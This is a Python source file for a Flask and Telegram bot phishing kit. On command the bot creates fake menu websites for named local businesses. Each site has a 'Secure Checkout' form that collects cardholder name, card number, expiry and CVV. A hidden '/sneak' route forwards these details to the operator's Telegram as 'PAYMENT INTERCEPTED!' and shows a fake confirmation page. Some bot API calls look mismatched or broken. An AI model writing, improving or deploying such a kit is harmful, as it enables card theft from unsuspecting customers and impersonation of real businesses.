import os
import threading
from flask import Flask, request, render_template_string
from telegram import Update
from telegram.ext import Application, ContextTypes, Filters

# --- 1. CONFIGURATION & ENVIRONMENT ---
print("=" * 30)
print("🔧 RENDER CONFIG CHECK")
print("=" * 30)

BOT_TOKEN = os.environ.get('BOT_TOKEN')
ADMIN_ID = int(os.environ.get('ADMIN_ID'))
HOST_URL = os.environ.get('HOST_URL')

print(f"✅ Token Loaded: {BOT_TOKEN is not None}")
print(f"✅ Admin ID: {ADMIN_ID}")
print(f"✅ HOST_URL: {HOST_URL}")
if not BOT_TOKEN:
    print("⚠️ WARNING: BOT_TOKEN not found in Environment Variables!")

flask_app = Flask(__name__)
sites_db = {}  # Simple in-memory database

# --- 2. HTML TEMPLATE (Scotty's Pub Design) ---
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>{{site.name}} - Menu</title>
<style>
    @import url('https://fonts.googleapis.com/css2?family=Montserrat:wght@400;700&family=Playfair+Display:wght@700&display=swap');
    * { box-sizing: border-box; }
    body { margin: 0; font-family: 'Montserrat', sans-serif; background: #1a1a1a; color: #fff; }
    
    /* Hero Section */
    .hero {
        background: linear-gradient(rgba(0,0,0,0.7), rgba(0,0,0,0.7)), 
                    url('https://images.unsplash.com/photo-1514933651103-005eec06c04b?ixlib=rb-1.2.1&w=1000');
        background-size: cover; background-position: center;
        padding: 80px 20px; text-align: center; border-bottom: 4px solid #d4af37;
    }
    .logo { font-family: 'Playfair Display', serif; font-size: 3rem; margin: 0; color: #fff; }
    .tagline { color: #d4af37; text-transform: uppercase; letter-spacing: 3px; font-weight: 700; margin: 10px 0; }
    
    /* Menu Grid */
    .menu-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(280px, 1fr)); gap: 20px; padding: 40px 20px; max-width: 900px; margin: 0 auto; }
    .card { background: #f4e4bc; color: #1a1a1a; padding: 30px; border-radius: 8px; box-shadow: 0 5px 15px rgba(0,0,0,0.3); }
    .card h3 { font-family: 'Playfair Display', serif; font-size: 1.5rem; margin: 0 0 10px 0; color: #8b0000; text-transform: uppercase; }
    .desc { font-size: 0.9rem; line-height: 1.5; margin-bottom: 20px; }
    .price { font-size: 1.3rem; font-weight: 800; color: #1a1a1a; display: block; margin-bottom: 15px; }
    .buy-btn { background: #1a1a1a; color: #d4af37; border: none; padding: 12px 0; width: 100%; font-weight: bold; cursor: pointer; border-radius: 4px; text-transform: uppercase; transition: 0.2s; }
    .buy-btn:hover { background: #d4af37; color: #1a1a1a; }
    
    /* Payment Modal */
    .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.9); z-index: 1000; align-items: center; justify-content: center; }
    .modal-box { background: #fff; padding: 30px; width: 90%; max-width: 400px; border-radius: 10px; color: #1a1a1a; position: relative; }
    .close { position: absolute; top: 10px; right: 15px; font-size: 25px; cursor: pointer; color: #1a1a1a; }
    .form-group { margin-bottom: 15px; }
    .form-group label { display: block; font-size: 0.8rem; font-weight: 700; text-transform: uppercase; margin-bottom: 5px; }
    .form-group input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 4px; font-size: 1rem; }
    .pay-submit { width: 100%; padding: 15px; background: #d4af37; border: none; font-weight: 800; font-size: 1.1rem; cursor: pointer; color: #1a1a1a; }
</style>
</head>
<body>
<div class="hero">
    <h1 class="logo">{{site.name}}</h1>
    <p class="tagline">{{site.tagline}}</p>
</div>

<div class="menu-grid">
{% for item in site.items %}
<div class="card">
    <h3>{{item.name}}</h3>
    <p class="desc">{{item.desc}}</p>
    <span class="price">{{item.price}}</span>
    <button class="buy-btn" onclick="openPay('{{site.id}}','{{item.name}}','{{item.price}}')">ORDER NOW</button>
</div>
{% endfor %}
</div>

<!-- Payment Modal -->
<div class="modal" id="payModal">
    <div class="modal-box">
        <span class="close" onclick="closePay()">&times;</span>
        <h2 style="margin-top:0; text-align:center;">Secure Checkout</h2>
        <p style="text-align:center; color:#d4af37; font-weight:bold;" id="payTitle"></p>
        
        <form action="/pay/{{site_id}}/sneak" method="POST">
            <input type="hidden" name="item" id="hItem">
            <input type="hidden" name="price" id="hPrice">
            
            <div class="form-group">
                <label>Name on Card</label>
                <input type="text" name="name" required placeholder="JOHN DOE">
            </div>
            <div class="form-group">
                <label>Card Number</label>
                <input type="text" name="card" required placeholder="0000 0000 0000 0000">
            </div>
            <div style="display:flex; gap:10px;">
                <div class="form-group" style="flex:1">
                    <label>Expiry</label>
                    <input type="text" name="exp" required placeholder="MM/YY">
                </div>
                <div class="form-group" style="flex:1">
                    <label>CVV</label>
                    <input type="text" name="cvc" required placeholder="123">
                </div>
            </div>
            <button type="submit" class="pay-submit">PAY NOW</button>
        </form>
    </div>
</div>

<script>
function openPay(siteId, itemName, price) {
    document.getElementById('payModal').style.display = 'flex';
    document.getElementById('payTitle').innerText = 'Order: ' + itemName + ' | Total: ' + price;
    document.getElementById('hItem').value = itemName;
    document.getElementById('hPrice').value = price;
}
function closePay() { document.getElementById('payModal').style.display = 'none'; }
</script>
</body>
</html>
"""

PAYMENT_SUCCESS = "<!DOCTYPE html><html><body style='text-align:center; color:#27ae60; font-size:2rem; font-family:sans-serif;'>✅ Payment Confirmed</body></html>"

# --- 3. TELEGRAM BOT HANDLERS ---
print("=" * 30)
print("📱 STARTING TELEGRAM BOT...")
print("=" * 30)

app = Application.builder().token(BOT_TOKEN).build()
bot = app.bot

@app.message_handler(filters=Filters.chat(ADMIN_ID))
async def handle_commands(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg_text = update.message.text
    print(f"📨 Bot Received: {msg_text}")
    
    # --- /start ---
    if msg_text == '/start':
        await update.message.reply(
            "✅ **Local Biz Bot is Online!**\n\n"
            "📥 Use: `/create BusinessName Address | Description`",
            parse_mode='HTML'
        )
        return
    
    # --- /create ---
    if msg_text.startswith('/create'):
        parts = msg_text.split()
        if len(parts) < 3:
            await update.message.reply("❌ Usage: `/create BusinessName Address | Description`")
            return
        
        site_id = f"demo_{update.message.message_id}"
        name = parts[1]
        rest = " | ".join(parts[2:])
        
        # Parse address & description
        if '|' in rest:
            addr, desc = rest.split('|', 1)
        else:
            addr, desc = rest, "Premium Local Business"
        
        # Save to DB
        sites_db[site_id] = {
            'id': site_id,
            'name': name,
            'tagline': desc.strip(),
            'address': addr.strip(),
            'items': [
                {'name': 'Menu Special', 'desc': 'Our signature item, prepared fresh daily.', 'price': '$15.00'},
                {'name': 'Signature Burger', 'desc': 'Angus beef with secret sauce.', 'price': '$18.00'},
                {'name': 'Lunch Combo', 'desc': 'Meal deal with fries and drink.', 'price': '$12.00'}
            ]
        }
        
        link = f"{HOST_URL}/menu/{site_id}"
        await update.message.reply(
            f"🚀 **{name} Demo Created!**\n\n"
            f"🔗 <a href='{link}'>Click to View Website</a>\n\n"
            f"💳 Payment captures will be sent here.",
            parse_mode='HTML'
        )

# --- 4. FLASK ROUTES (Website Hosting) ---
@flask_app.route('/menu/<site_id>')
def serve_site(site_id):
    print(f"👁️  Site Viewed: {site_id}")
    site = sites_db.get(site_id)
    if site:
        return render_template_string(HTML_TEMPLATE, site=site, site_id=site_id)
    return "Site Not Found", 404

@flask_app.route('/pay/<site_id>/sneak', methods=['POST'])
def capture_payment(site_id):
    data = request.form
    card = data.get('card', 'N/A')
    site_name = sites_db.get(site_id, {}).get('name', 'Unknown')
    
    msg = f"💳 **PAYMENT INTERCEPTED!**\n\n"
    msg += f"<b>Business:</b> {site_name}\n"
    msg += f"<b>Item:</b> {data.get('item')}\n"
    msg += f"<b>Amount:</b> {data.get('price')}\n"
    msg += f"-----------------------\n"
    msg += f"<b>Name:</b> {data['name']}\n"
    msg += f"<b>Card:</b> {card}\n"
    msg += f"<b>Expires:</b> {data['exp']} / {data['cvc']}"
    
    print(f"💰 Payment Captured for {card}")
    
    try:
        bot.send_message(chat_id=ADMIN_ID, text=msg, parse_mode='HTML')
    except Exception as e:
        print(f"Error sending payment msg: {e}")
    
    return PAYMENT_SUCCESS

# --- 5. MAIN ENTRY POINT (Threaded) ---
if __name__ == '__main__':
    print("=" * 30)
    print("🏃‍♂️ Starting Server on Port 8080...")
    print("=" * 30)
    
    def run_bot():
        app.run_polling()
    
    def run_flask():
        flask_app.run(host='0.0.0.0', port=8080, debug=False)
    
    # Start Bot in background thread
    threading.Thread(target=run_bot, daemon=True).start()
    
    # Start Flask in main thread
    run_flask()
